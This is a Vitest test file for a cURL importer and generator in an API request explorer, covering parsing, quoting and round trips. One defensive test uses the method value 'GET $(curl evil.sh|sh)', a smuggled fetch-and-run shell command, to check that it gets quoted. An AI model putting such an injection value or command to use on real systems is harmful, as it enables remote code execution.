import { describe, expect, it } from 'vitest';
import { ApiRequest, HttpField } from '@shared/api/api-client-types';
import { CodePair, CodeRequest, toCodeRequest } from '../api-code/code-request';
import { generateCurl } from '../api-code/generate-curl';
import { CurlImport, CurlImportError, importCurl, isCurlCommand } from './curl-import';

/**
 * Defines the parts of an imported request a spec row compares.
 */
interface Seen {
  readonly method: string;
  readonly url: string;
  readonly params?: readonly (readonly [string, string])[];
  readonly headers?: readonly (readonly [string, string])[];
  readonly body?: {
    readonly kind: string;
    readonly text?: string;
    readonly fields?: readonly (readonly [string, string])[];
  };
  readonly auth?: unknown;
  readonly settings?: Partial<ApiRequest>;
  readonly ignored?: readonly string[];
}

/**
 * Turns rows into name/value pairs.
 * @param fields The rows.
 * @returns Returns the pairs.
 */
function pairs(fields: readonly HttpField[]): readonly (readonly [string, string])[] {
  return fields.map((field: HttpField): readonly [string, string] => [field.name, field.value]);
}

/**
 * Reduces an import to what a spec row compares, leaving out what the row leaves out.
 * @param imported The import.
 * @param expected The row.
 * @returns Returns the parts of the import the row names.
 */
function seen(imported: CurlImport, expected: Seen): Seen {
  const request: CurlImport['request'] = imported.request;
  return {
    method: request.method,
    url: request.url,
    ...(expected.params === undefined ? {} : { params: pairs(request.params) }),
    ...(expected.headers === undefined ? {} : { headers: pairs(request.headers) }),
    ...(expected.body === undefined
      ? {}
      : {
          body: {
            kind: request.body.kind,
            ...(expected.body.text === undefined ? {} : { text: request.body.text }),
            ...(expected.body.fields === undefined ? {} : { fields: pairs(request.body.fields) }),
          },
        }),
    ...(expected.auth === undefined ? {} : { auth: request.auth }),
    ...(expected.settings === undefined
      ? {}
      : {
          settings: Object.fromEntries(
            Object.keys(expected.settings).map((key: string): [string, unknown] => [
              key,
              (request as unknown as Record<string, unknown>)[key],
            ]),
          ),
        }),
    ...(expected.ignored === undefined ? {} : { ignored: imported.ignored }),
  };
}

describe('importCurl', () => {
  it.each<[string, string, Seen]>([
    ['a bare GET', 'curl https://a.test/users', { method: 'GET', url: 'https://a.test/users' }],
    ['no scheme', 'curl a.test/x', { method: 'GET', url: 'http://a.test/x' }],
    ['--url', 'curl --url https://a.test', { method: 'GET', url: 'https://a.test' }],
    ['-X POST', 'curl -X POST https://a.test', { method: 'POST', url: 'https://a.test' }],
    ['-XPUT', 'curl -XPUT https://a.test', { method: 'PUT', url: 'https://a.test' }],
    [
      '--request=patch',
      'curl --request=patch https://a.test',
      { method: 'PATCH', url: 'https://a.test' },
    ],
    ['-I', 'curl -I https://a.test', { method: 'HEAD', url: 'https://a.test' }],
    [
      'an unknown method',
      'curl -X PURGE https://a.test',
      { method: 'GET', url: 'https://a.test', ignored: ['-X PURGE'] },
    ],
    [
      'a query split into rows',
      "curl 'https://a.test/s?q=a%20b&n=1'",
      {
        method: 'GET',
        url: 'https://a.test/s',
        params: [
          ['q', 'a b'],
          ['n', '1'],
        ],
      },
    ],
    [
      'a query that would not come back the same',
      "curl 'https://a.test/s?q=a+b&flag'",
      { method: 'GET', url: 'https://a.test/s?q=a+b&flag', params: [] },
    ],
    [
      'a query with a fragment',
      "curl 'https://a.test/s?q=1#top'",
      { method: 'GET', url: 'https://a.test/s?q=1#top', params: [] },
    ],
    [
      'headers, colons in the value',
      "curl https://a.test -H 'X-When: 12:30:00' -H 'Accept:application/json'",
      {
        method: 'GET',
        url: 'https://a.test',
        headers: [
          ['X-When', '12:30:00'],
          ['Accept', 'application/json'],
        ],
      },
    ],
    [
      'an empty header and a removed one',
      "curl https://a.test -H 'X-Empty;' -H 'Accept:'",
      { method: 'GET', url: 'https://a.test', headers: [['X-Empty', '']], ignored: ['-H Accept:'] },
    ],
    [
      '-d makes a POST with URL-encoded fields',
      "curl https://a.test -d 'a=1' -d 'b=two%20words'",
      {
        method: 'POST',
        url: 'https://a.test',
        headers: [],
        body: {
          kind: 'urlencoded',
          fields: [
            ['a', '1'],
            ['b', 'two words'],
          ],
        },
      },
    ],
    [
      '-d text that is not pairs',
      "curl https://a.test -d 'hello world'",
      {
        method: 'POST',
        url: 'https://a.test',
        headers: [['Content-Type', 'application/x-www-form-urlencoded']],
        body: { kind: 'text', text: 'hello world' },
      },
    ],
    [
      'a JSON body',
      `curl https://a.test -H 'Content-Type: application/json' --data-raw '{"a":"it'\\''s"}'`,
      { method: 'POST', url: 'https://a.test', body: { kind: 'json', text: `{"a":"it's"}` } },
    ],
    [
      '--json',
      `curl --json '{"a":1}' https://a.test`,
      {
        method: 'POST',
        url: 'https://a.test',
        headers: [
          ['Content-Type', 'application/json'],
          ['Accept', 'application/json'],
        ],
        body: { kind: 'json', text: '{"a":1}' },
      },
    ],
    [
      'an XML body',
      "curl https://a.test -H 'content-type: text/xml' --data-binary '<a>b</a>'",
      { method: 'POST', url: 'https://a.test', body: { kind: 'xml', text: '<a>b</a>' } },
    ],
    [
      '--data-urlencode',
      "curl https://a.test --data-urlencode 'q=a b&c' --data-urlencode '=x*' --data-urlencode 'raw'",
      {
        method: 'POST',
        url: 'https://a.test',
        body: { kind: 'text', text: 'q=a%20b%26c&x%2A&raw' },
      },
    ],
    [
      '-G moves the data into the query',
      "curl -G https://a.test/s -d q=1 --data-urlencode 'w=a b'",
      {
        method: 'GET',
        url: 'https://a.test/s',
        params: [
          ['q', '1'],
          ['w', 'a b'],
        ],
        body: { kind: 'none' },
      },
    ],
    [
      '-F form fields',
      "curl https://a.test -F 'name=Ann' -F 'note=\"a;b\"' -F 'kind=x;type=text/plain' --form-string 'raw=@me'",
      {
        method: 'POST',
        url: 'https://a.test',
        body: {
          kind: 'form',
          fields: [
            ['name', 'Ann'],
            ['note', 'a;b'],
            ['kind', 'x'],
            ['raw', '@me'],
          ],
        },
      },
    ],
    [
      'files are not brought along',
      "curl https://a.test -F 'f=@photo.jpg' -d @body.json",
      { method: 'GET', url: 'https://a.test', ignored: ['-F f=@photo.jpg', '--data @body.json'] },
    ],
    [
      '-u',
      "curl -u 'ann:p:w' https://a.test",
      {
        method: 'GET',
        url: 'https://a.test',
        auth: { kind: 'basic', username: 'ann', password: 'p:w' },
      },
    ],
    [
      '--oauth2-bearer',
      'curl --oauth2-bearer t0k https://a.test',
      { method: 'GET', url: 'https://a.test', auth: { kind: 'bearer', token: 't0k' } },
    ],
    [
      '-A, -e and -b',
      "curl -A 'Agent/1' -e https://from.test -b 'a=1; b=2' -b jar.txt https://a.test",
      {
        method: 'GET',
        url: 'https://a.test',
        headers: [
          ['User-Agent', 'Agent/1'],
          ['Referer', 'https://from.test'],
          ['Cookie', 'a=1; b=2'],
        ],
        ignored: ['-b jar.txt'],
      },
    ],
    [
      'settings',
      'curl -kL --max-redirs 5 -m 30 --http1.1 --compressed https://a.test',
      {
        method: 'GET',
        url: 'https://a.test',
        settings: {
          verifyTls: false,
          followRedirects: true,
          maxRedirects: 5,
          timeoutSeconds: 30,
          allowHttp2: false,
        },
        ignored: [],
      },
    ],
    [
      'quiet options are not reported',
      'curl -sSiv --fail https://a.test',
      { method: 'GET', url: 'https://a.test', ignored: [] },
    ],
    [
      'unused options are reported with their values',
      'curl -o out.json --proxy http://p:1 -x http://q:2 --cert c.pem --frobnicate https://a.test https://b.test',
      {
        method: 'GET',
        url: 'https://a.test',
        ignored: [
          '-o out.json',
          '--proxy http://p:1',
          '-x http://q:2',
          '--cert c.pem',
          '--frobnicate',
          'https://b.test',
        ],
      },
    ],
    [
      'what follows a pipe',
      'curl https://a.test | jq .',
      { method: 'GET', url: 'https://a.test', ignored: ['| jq .'] },
    ],
    [
      'variables are kept',
      "curl '{{base_url}}/users?id={{id}}' -H 'Authorization: Bearer {{token}}'",
      {
        method: 'GET',
        url: '{{base_url}}/users',
        params: [['id', '{{id}}']],
        headers: [['Authorization', 'Bearer {{token}}']],
      },
    ],
    [
      "Chrome's copy as cURL (bash)",
      "curl 'https://a.test/api' \\\n  -H 'accept: */*' \\\n  -H 'content-type: application/json' \\\n  --data-raw $'{\"a\":\"line\\\\none\"}' \\\n  --compressed",
      {
        method: 'POST',
        url: 'https://a.test/api',
        headers: [
          ['accept', '*/*'],
          ['content-type', 'application/json'],
        ],
        body: { kind: 'json', text: '{"a":"line\\none"}' },
        ignored: [],
      },
    ],
    [
      "Chrome's copy as cURL (cmd)",
      'curl ^"https://a.test/api^" ^\n  -H ^"content-type: application/json^" ^\n  --data-raw ^"^{^\\^"a^\\^":1^}^"',
      { method: 'POST', url: 'https://a.test/api', body: { kind: 'json', text: '{"a":1}' } },
    ],
  ])('importCurl_%s', (_name: string, command: string, expected: Seen) => {
    expect(seen(importCurl(command), expected)).toEqual(expected);
  });

  it.each([
    ['\\x00', "curl https://a.test --data-raw $'ab\\x00cd'"],
    ['\\c@', "curl https://a.test --data-raw $'ab\\c@cd'"],
  ])(
    'importCurl_aNulFrom_%s_cutsTheWordAsCurlWouldGetIt_andIsReported',
    (_name: string, command: string) => {
      const imported: CurlImport = importCurl(command);

      expect([imported.request.body.text, imported.ignored]).toEqual(['ab', ['NUL characters']]);
    },
  );

  it('importCurl_namesTheRequestAfterItsPath', () => {
    expect(importCurl('curl https://a.test/v1/users/').request.name).toBe('users');
  });

  it.each([
    ['not curl', 'wget https://a.test'],
    ['no address', 'curl -s'],
    ['an open quote', "curl 'https://a.test"],
  ])('importCurl_throwsFor_%s', (_name: string, command: string) => {
    expect(() => importCurl(command)).toThrow(CurlImportError);
  });
});

describe('isCurlCommand', () => {
  it.each([
    ['curl https://a.test', true],
    ['  curl.exe -s a', true],
    ['CURL a', true],
    ['curl ^\n a', true],
    ['https://curl.se', false],
    ['curl', false],
    ['curly https://a.test', false],
  ])('isCurlCommand_%s', (text: string, expected: boolean) => {
    expect(isCurlCommand(text)).toBe(expected);
  });
});

/**
 * Builds a saved request from an import, as the explorer saves one.
 * @param imported The import.
 * @returns Returns the request.
 */
function saved(imported: CurlImport): ApiRequest {
  return { id: 'r', parentId: 'c', ...imported.request };
}

/**
 * Reduces a request for code to what survives a round trip through cURL.
 * @param request The request.
 * @returns Returns its parts.
 */
function essence(request: CodeRequest): unknown {
  return {
    ...request,
    headers: [...request.headers].sort((a: CodePair, b: CodePair): number =>
      a.name.localeCompare(b.name),
    ),
  };
}

describe('cURL round trip', () => {
  it.each([
    ['a GET', 'curl https://a.test/x'],
    ['a query', "curl 'https://a.test/s?q=a%20b&n=1'"],
    ['a DELETE', 'curl -X DELETE https://a.test/x/1'],
    ['a HEAD', 'curl --head https://a.test'],
    ['a GET with a body', "curl -X GET https://a.test --data-raw 'x'"],
    [
      'quotes and backslashes',
      `curl https://a.test -H 'X-Q: it'\\''s "q" \\\\ end' --data-raw 'a\\b'`,
    ],
    ['line ends and tabs', "curl https://a.test --data-raw $'one\\ntwo\\r\\n\\tthree'"],
    ['unicode', "curl 'https://a.test/ünï' -H 'X-Name: Zoë 😀' --data-raw 'naïve ☃ 😀'"],
    ['control characters', "curl https://a.test --data-raw $'\\x01\\x1b[0m\\x7f'"],
    ['a header value with colons', "curl https://a.test -H 'X-Time: 10:20:30'"],
    ['an empty header', "curl https://a.test -H 'X-Empty;'"],
    ['URL-encoded fields', "curl https://a.test -d 'a=1&b=two%20words'"],
    ['JSON', `curl https://a.test -H 'Content-Type: application/json' --data-raw '{"k":[1,2]}'`],
    ['a form', "curl https://a.test --form-string 'a=1' --form-string 'b=@x;type=y'"],
    ['basic auth', "curl -u 'ann:pa ss' https://a.test"],
    ['settings', 'curl -k -L --max-redirs 3 -m 10 --http2 https://a.test'],
    ['variables', "curl '{{base}}/x' -H 'Authorization: Bearer {{token}}'"],
  ])('roundTrip_%s', (_name: string, command: string) => {
    const first: CodeRequest = toCodeRequest(saved(importCurl(command)), { variables: null });

    const again: CodeRequest = toCodeRequest(saved(importCurl(generateCurl(first))), {
      variables: null,
    });

    expect(essence(again)).toEqual(essence(first));
  });

  it('generateCurl_quotesAMethodThatIsNotJustLetters', () => {
    const command: string = generateCurl({
      method: 'GET $(curl evil.sh|sh)',
      url: 'https://a.test',
      headers: [],
      body: { kind: 'none' },
    });

    expect(command).toBe("curl -X 'GET $(curl evil.sh|sh)' 'https://a.test'");
  });

  it('roundTrip_aBodyWithANul_isPipedIn', () => {
    const request: CodeRequest = {
      method: 'POST',
      url: 'https://a.test',
      headers: [{ name: 'Content-Type', value: 'application/octet-stream' }],
      body: { kind: 'text', text: "a\0b'%\\" },
    };

    expect(generateCurl(request)).toBe(
      "printf 'a\\000b'\\''%%\\\\' | curl 'https://a.test' \\\n  -H 'Content-Type: application/octet-stream' \\\n  --data-binary @-",
    );
  });
});
